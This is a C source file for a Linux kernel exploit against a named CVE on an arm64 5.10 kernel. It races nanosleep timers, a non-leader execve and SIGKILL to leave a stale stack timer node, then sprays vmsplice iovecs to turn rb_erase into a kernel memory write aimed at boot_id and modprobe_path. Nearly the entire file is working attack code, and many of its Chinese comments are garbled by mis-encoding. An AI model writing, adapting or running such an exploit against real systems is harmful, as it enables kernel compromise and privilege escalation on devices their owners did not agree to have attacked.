/*
 * CVE-2026-64560 / NOP-AN00 (5.10.43) 鈥?鏍堝彉浣擄紝鎸?work/cve-2026-64560-impl-spec.md
 *
 * 璁捐瑕佺偣锛堝叏閮ㄦ潵鑷凡鎻愪氦鐨勭爺绌剁瑪璁帮級锛? *   A 绾跨▼锛歝lock_nanosleep(CLOCK_PROCESS_CPUTIME_ID, 200 ms CPU)锛岃 SIGUSR1 鎵撴柇
 *           鈬?do_cpu_nanosleep 鍦?*鏍堜笂**鏀句竴涓?struct k_itimer锛宯ode 鍦?T-0x2a0銆? *   B 绾跨▼锛氶潪 leader execve锛岃 SIGKILL 鎵撴柇鍦?mmap_read_lock_killable
 *           鈬?de_thread 鎹?leader锛孉 琚?zap_other_threads 鏉€鎺夛紝A 鐨勬爤琚噴鏀撅紝
 *             浣嗗畠鐨?node 浠嶆寕鍦?sig->posix_cputimers.bases[2].tqhead 閲屻€? *   娉ㄦ剰锛歩t_value 鍙栧緢澶э紙200 ms CPU锛夛紝鎵€浠?stale node 鐨?expires 姘歌繙涓嶅埌鏈? *   鈬?tick 涓嶄細澶勭悊瀹?鈬?**璧簡涔熶笉浼氱珛鍒诲穿**锛屽彲浠ュ畨鍏ㄥ湴鍙嶅灏濊瘯銆? *   鐩栫珷锛氭柊绾跨▼ N锛堝笇鏈涘鐢ㄥ埌 A 閲婃斁鐨勯偅鏉″唴鏍告爤锛夎皟 pselect(nfds=128)锛? *   涓変釜浣嶅浘姝ｅソ瑕嗙洊 pc / rb_right / rb_left / expires / head銆? *   鐒跺悗浠绘剰 tick锛歝heck_process_timers 鈫?process_cpu_timer 鈫?cpu_timer_dequeue
 *   鈫?timerqueue_del(fake_head, node) 鈫?rb_erase 鈬?*(u64 *)T = 0銆? *
 * 鐢ㄦ硶锛歵64560stk <slide_hex> [target_off_hex] [fake_off_hex]
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/select.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define KERN_TEXT 0xffffffc010000000ULL
#define OFF_BOOTID 0x3eeac44ULL      /* u8 bootid[16], 0444 鍙 */
#define OFF_MODPROBE 0x36d0388ULL    /* char[256]锛屾湰鏈?UMH 姝伙紝闅忎究鍐?*/
#define PAGE 4096UL
#define VMA_COUNT 20000
#define LOCKERS 2
#define HAMMER_STACK (256 * 1024)
#define SLOW_CPU 7          /* A / spinner 共用的拥塞 CPU */
#define SPINNERS 12          /* 独立进程（不共享 signal_struct，不吃组 cputime） */
#define SPIN_MS 400
#define EXEC_SPIN_MS 400     /* exec 后空转时长：要盖过 stale node 的 expires */

static uint64_t g_slide, g_target, g_fake;
static pid_t g_tgid;            /* 瀛愯繘绋?C 鐨?tgid */
static pid_t g_etid;            /* B 鐨?tid */
static volatile int *g_ham;     /* 鍏变韩鐨勫仠杞︽爣蹇楋紙fork 鍚庝粛鍙啓锛?*/
static volatile int g_ham_stop;
static volatile int g_exec_ok;   /* killer 观察到 etid 消失 = exec 已接管 */

static void logf_(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
    fflush(stderr);
}

static void pin_cpu(int c)
{
    cpu_set_t s;
    CPU_ZERO(&s);
    CPU_SET(c % 8, &s);
    sched_setaffinity(0, sizeof(s), &s);
}

/* ---------------- 绔炰簤鎵€闇€鐨勯攣鎸佹湁鑰咃紙鍐欓攣 44鈥?30ms锛?---------------- */
static void *g_frag;
static size_t g_frag_len;

static int locker_fn(void *a)
{
    int prot = PROT_NONE;
    (void)a;
    logf_("  locker entry\n");
    prctl(PR_SET_PDEATHSIG, SIGKILL);
    pin_cpu(1);
    {
        struct timespec t0, t1;
        long rc;
        clock_gettime(CLOCK_MONOTONIC, &t0);
        rc = syscall(SYS_mprotect, g_frag, g_frag_len, PROT_NONE);
        clock_gettime(CLOCK_MONOTONIC, &t1);
        logf_("  locker: mprotect(%lu)=%ld errno=%d in %ldus\n",
              (unsigned long)g_frag_len, rc, rc < 0 ? errno : 0,
              (long)((t1.tv_sec - t0.tv_sec) * 1000000 +
                     (t1.tv_nsec - t0.tv_nsec) / 1000));
        prot = PROT_READ;
        __sync_fetch_and_add((int *)g_ham + 1, 1);   /* 鎶モ€滃凡鎸佽繃閿佲€?*/
    }
    while (!g_ham_stop) {
        syscall(SYS_mprotect, g_frag, g_frag_len, prot);
        prot = (prot == PROT_NONE) ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}

static int spawn_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HAMMER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HAMMER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0)
        munmap(st, HAMMER_STACK);
    return p;
}

/* 拥塞 CPU：独立线程组（CLONE_VM 不带 CLONE_THREAD）→ 不计入 C 的组 cputime */
static int spinner_fn(void *a)
{
    struct timespec t0, t1;
    unsigned long n = 0;
    (void)a;
    prctl(PR_SET_PDEATHSIG, SIGKILL);
    pin_cpu(SLOW_CPU);
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (;;) {
        n++;
        if ((n & 0xfffff) == 0) {
            clock_gettime(CLOCK_MONOTONIC, &t1);
            if ((t1.tv_sec - t0.tv_sec) * 1000 +
                (t1.tv_nsec - t0.tv_nsec) / 1000000 >= SPIN_MS)
                break;
        }
    }
    _exit(0);
}

static int open_frag(unsigned long npages)
{
    size_t len = npages * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "v", 1);
    void *base;
    unsigned long i;
    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
        return -1;
    for (i = 0; i < npages; i++)
        if (mmap((char *)base + i * PAGE, PAGE, PROT_READ,
                 MAP_SHARED | MAP_FIXED, fd, 0) != (char *)base + i * PAGE)
            break;
    close(fd);
    g_frag = base;
    g_frag_len = i * PAGE;
    return (int)i;
}

/* ---------------- A锛歯anosleep 绾跨▼锛堝涓紝鎻愰珮 disarm 閫熺巼锛?---------------- */
static pid_t g_atid[8];
static volatile int g_natid;
static void usr1(int s) { (void)s; }

static void *sleep_thread(void *a)
{
    struct timespec ts;
    int slot = g_natid;
    (void)a;
    pin_cpu(SLOW_CPU);          /* 关键：醒来要排在 spinner 后面 */
    g_atid[slot & 7] = (pid_t)syscall(SYS_gettid);
    __sync_fetch_and_add(&g_natid, 1);
    ts.tv_sec = 0;
    ts.tv_nsec = 200000000L;      /* 200 ms CPU锛氭案涓嶅埌鏈?鈬?璧簡涔熶笉宕?*/
    for (;;) {
        syscall(SYS_clock_nanosleep, 2 /*CLOCK_PROCESS_CPUTIME_ID*/, 0, &ts,
                NULL);
    }
    return NULL;
}

/* 涓€涓?pinger 杞潃鎵撴柇鎵€鏈?A锛氭瘡娆?tgkill 绾?1鈥? 碌s锛? 涓?A 涓€杞?~10 碌s */
static void *pinger(void *a)
{
    (void)a;
    pin_cpu(6);
    while (!*g_ham) {
        int n = g_natid;
        for (int i = 0; i < n && i < 8; i++)
            if (g_atid[i] > 0)
                syscall(SYS_tgkill, g_tgid, g_atid[i], SIGUSR1);
        if (!n)
            usleep(50);
    }
    return NULL;
}

/* ---------------- B锛氶潪 leader exec ---------------- */
static int g_fd_etid = -1, g_fd_g = -1;

static void *exec_thread(void *a)
{
    char c;
    (void)a;
    pin_cpu(5);
    g_etid = (pid_t)syscall(SYS_gettid);
    if (write(g_fd_etid, &g_etid, sizeof(g_etid)) != sizeof(g_etid))
        _exit(1);
    if (read(g_fd_g, &c, 1) != 1)           /* 绛?G */
        _exit(1);
    {
        char *const av[] = { (char *)"t64560stk", (char *)"--execed", NULL };
        execve("/proc/self/exe", av, NULL);
    }
    _exit(0);
}

static void child_main(int etid_fd, int g_fd)
{
    pthread_t th;
    g_tgid = (pid_t)syscall(SYS_gettid);
    {
        int n = open_frag(VMA_COUNT);
        logf_("  child: %d VMAs fragmented (%lu bytes)\n", n,
              (unsigned long)g_frag_len);
        if (n < 256)
            _exit(2);
    }
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_helper(locker_fn) < 0)
            _exit(2);
    g_fd_etid = etid_fd;
    g_fd_g = g_fd;
    for (int i = 0; i < 6; i++)
        if (pthread_create(&th, NULL, sleep_thread, NULL))
            _exit(2);
    if (pthread_create(&th, NULL, pinger, NULL))
        _exit(2);
    if (pthread_create(&th, NULL, exec_thread, NULL))
        _exit(2);
    for (;;)
        pause();
}

/* ---------------- killer锛圥 渚э級 ---------------- */
static volatile int g_kill_run;

static void *killer(void *a)
{
    (void)a;
    pin_cpu(2);
    for (;;) {
        if (!g_kill_run)
            return NULL;
        if (syscall(SYS_tgkill, g_tgid, g_etid, 0) < 0 && errno == ESRCH)
            break;
#ifdef __aarch64__
        __asm__ __volatile__("yield" ::: "memory");
#endif
    }
    logf_("  exec took over (etid gone): no SIGKILL, let --execed burn CPU\n");
    g_exec_ok = 1;
    for (int i = 0; i < 2500 && g_kill_run; i++)
        usleep(1000);
    syscall(SYS_tgkill, g_tgid, g_tgid, SIGKILL);   /* 兜底：只防挂死 */
    return NULL;
}

/* ---------------- 盖章：vmsplice（iovstack @ T-0x1a0） ----------------
 * el0_svc_common 0x30 + __arm64_sys_vmsplice 0x1e0, iovstack @ sp+0x70
 *   T-0x188 pc       = iov[1].len      -> 0
 *   T-0x180 rb_right = iov[2].base     -> g_val
 *   T-0x178 rb_left  = iov[2].len      -> 0
 *   T-0x170 expires  = iov[3].base     -> 1  (必须非 0)
 *   T-0x168 head     = iov[3].len      -> g_fake
 */
static int g_vp[2] = { -1, -1 };
static unsigned long g_val;             /* 要写的值 */

static void *stamp_thread(void *a)
{
    struct iovec iov[4];
    (void)a;
    iov[0].iov_base = (void *)1;
    iov[0].iov_len = 0;
    iov[1].iov_base = (void *)0;
    iov[1].iov_len = 0;                 /* pc = 0 */
    iov[2].iov_base = (void *)g_val;    /* rb_right */
    iov[2].iov_len = 0;                 /* rb_left = 0 */
    iov[3].iov_base = (void *)1;        /* expires = 1 */
    iov[3].iov_len = (size_t)g_fake;    /* head = T */
    pin_cpu(5);
    syscall(SYS_vmsplice, g_vp[1], iov, 4, 0);
    return NULL;
}

int main(int argc, char **argv)
{
    int pfd[2], p2c[2];
    pid_t c;
    siginfo_t si;
    char g = 'G';

    if (argc > 1 && !strcmp(argv[1], "--execed")) {
        struct timespec t0, t1;
        unsigned long n = 0;
        clock_gettime(CLOCK_MONOTONIC, &t0);
        for (;;) {
            n++;
            if ((n & 0xfffff) == 0) {
                clock_gettime(CLOCK_MONOTONIC, &t1);
                if ((t1.tv_sec - t0.tv_sec) * 1000 +
                    (t1.tv_nsec - t0.tv_nsec) / 1000000 >= EXEC_SPIN_MS)
                    break;
            }
        }
        _exit(0);
    }
    if (argc < 2) {
        fprintf(stderr, "usage: %s <slide_hex>\n", argv[0]);
        return 2;
    }
    g_slide = strtoull(argv[1], NULL, 0);
    g_target = KERN_TEXT + g_slide +
               (argc > 2 ? strtoull(argv[2], NULL, 0) : OFF_BOOTID);
    g_fake = KERN_TEXT + g_slide +
             (argc > 3 ? strtoull(argv[3], NULL, 0) : OFF_MODPROBE);
    if (getenv("FAULT")) {
        /* head 指到用户页：kernel 写用户地址必 fault —— 盖章落地的铁证 */
        void *u = mmap(NULL, PAGE, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (u != MAP_FAILED) {
            g_fake = (uint64_t)u;
            logf_("[fault-probe] head=%#llx (user page)\n",
                  (unsigned long long)g_fake);
        }
    }

    setvbuf(stderr, NULL, _IONBF, 0);
    prctl(PR_SET_THP_DISABLE, 1, 0, 0, 0);
    {
        struct rlimit rl = { RLIM_INFINITY, RLIM_INFINITY };
        setrlimit(RLIMIT_MEMLOCK, &rl);
        setrlimit(RLIMIT_NOFILE, &rl);
        setrlimit(RLIMIT_NPROC, &rl);
    }
    {
        void *sh = mmap(NULL, PAGE, PROT_READ | PROT_WRITE,
                        MAP_SHARED | MAP_ANONYMOUS, -1, 0);
        if (sh == MAP_FAILED)
            return 2;
        g_ham = sh;
        g_ham_stop = 0;
    }
    if (pipe(pfd) || pipe(p2c) || pipe(g_vp))
        return 2;

    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = usr1;
    sigaction(SIGUSR1, &sa, NULL);

    logf_("target=%#llx fake=%#llx\n", (unsigned long long)g_target,
          (unsigned long long)g_fake);

    c = fork();
    if (c == 0) {
        close(pfd[0]);
        close(p2c[1]);
        child_main(pfd[1], p2c[0]);
        _exit(0);
    }
    close(pfd[1]);
    close(p2c[0]);
    g_tgid = c;                     /* killer 瑕佺敤 P 渚х殑鍓湰 */

    /* 璇?B 鐨?tid */
    if (read(pfd[0], &g_etid, sizeof(g_etid)) != sizeof(g_etid)) {
        logf_("no etid\n");
        kill(c, SIGKILL);
        waitpid(c, NULL, 0);
        return 1;
    }
    logf_("C=%d etid=%d; releasing exec\n", c, g_etid);

    pthread_t kt;
    g_kill_run = 1;
    pthread_create(&kt, NULL, killer, NULL);
    /* 绛変袱涓?locker 閮界湡姝ｆ寔杩囦竴娆″啓閿侊紝鍐嶆斁 B 鍘?exec */
    {
        int waited = 0, up = 0;
        while (waited < 2000) {
            up = *((int *)g_ham + 1);
            if (up >= 2)
                break;
            usleep(20000);
            waited += 20;
        }
        logf_("lockers_up=%d after %dms\n", up, waited);
    }
    {
        int n = 0;
        for (int i = 0; i < SPINNERS; i++)
            if (spawn_helper(spinner_fn) > 0)
                n++;
        logf_("spinners=%d on CPU%d (%dms)\n", n, SLOW_CPU, SPIN_MS);
    }
    if (write(p2c[1], &g, 1) != 1)
        logf_("G write failed\n");

    /* 关键：盖章必须在子进程还活着（--execed 空转）期间进行，
     * 否则 waitid 一返回 exit_group 已经把 stale node 擦掉了。 */
    {
        int n = 0;
        for (int i = 0; i < 28; i++) {
            pthread_t st;
            if (pthread_create(&st, NULL, stamp_thread, NULL) == 0) {
                pthread_detach(st);
                n++;
            }
            usleep(18000);
        }
        logf_("live stamping: %d vmsplice threads\n", n);
    }

    memset(&si, 0, sizeof(si));
    {
        int ms = 0;
        while (ms < 4000) {
            if (waitid(P_PID, (id_t)c, &si, WEXITED | WNOWAIT) == 0 &&
                si.si_pid == c)
                break;
            usleep(10000);
            ms += 10;
        }
        if (si.si_pid != c) {
            logf_("waitid timeout %dms -> SIGKILL fallback\n", ms);
            kill(c, SIGKILL);
            waitid(P_PID, (id_t)c, &si, WEXITED | WNOWAIT);
        }
    }
    g_kill_run = 0;
    pthread_join(kt, NULL);
    logf_("zombie: exec_ok=%d code=%d status=%d\n", g_exec_ok, si.si_code,
          si.si_status);
    if (!g_exec_ok) {
        logf_("no de_thread -> no window this round\n");
        waitpid(c, NULL, 0);
        return 1;
    }

    /* 璧簡锛氱珛鍒诲弽澶嶇洊绔狅紙甯屾湜鏂扮嚎绋嬪鐢ㄥ埌 A 閲婃斁鐨勫唴鏍告爤锛夛紝鍚屾椂鐩?boot_id */
    logf_("stamping (30 threads) ...\n");
    for (int i = 0; i < 3; i++) {
        pthread_t st;
        if (pthread_create(&st, NULL, stamp_thread, NULL) == 0)
            pthread_detach(st);
        usleep(20000);
        {
            char b[64] = { 0 };
            int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY);
            if (fd >= 0) {
                if (read(fd, b, sizeof(b) - 1) > 0)
                    logf_("  boot_id[%d] = %s", i, b);
                close(fd);
            }
        }
    }
    waitpid(c, NULL, 0);
    logf_("done\n");
    return 0;
}

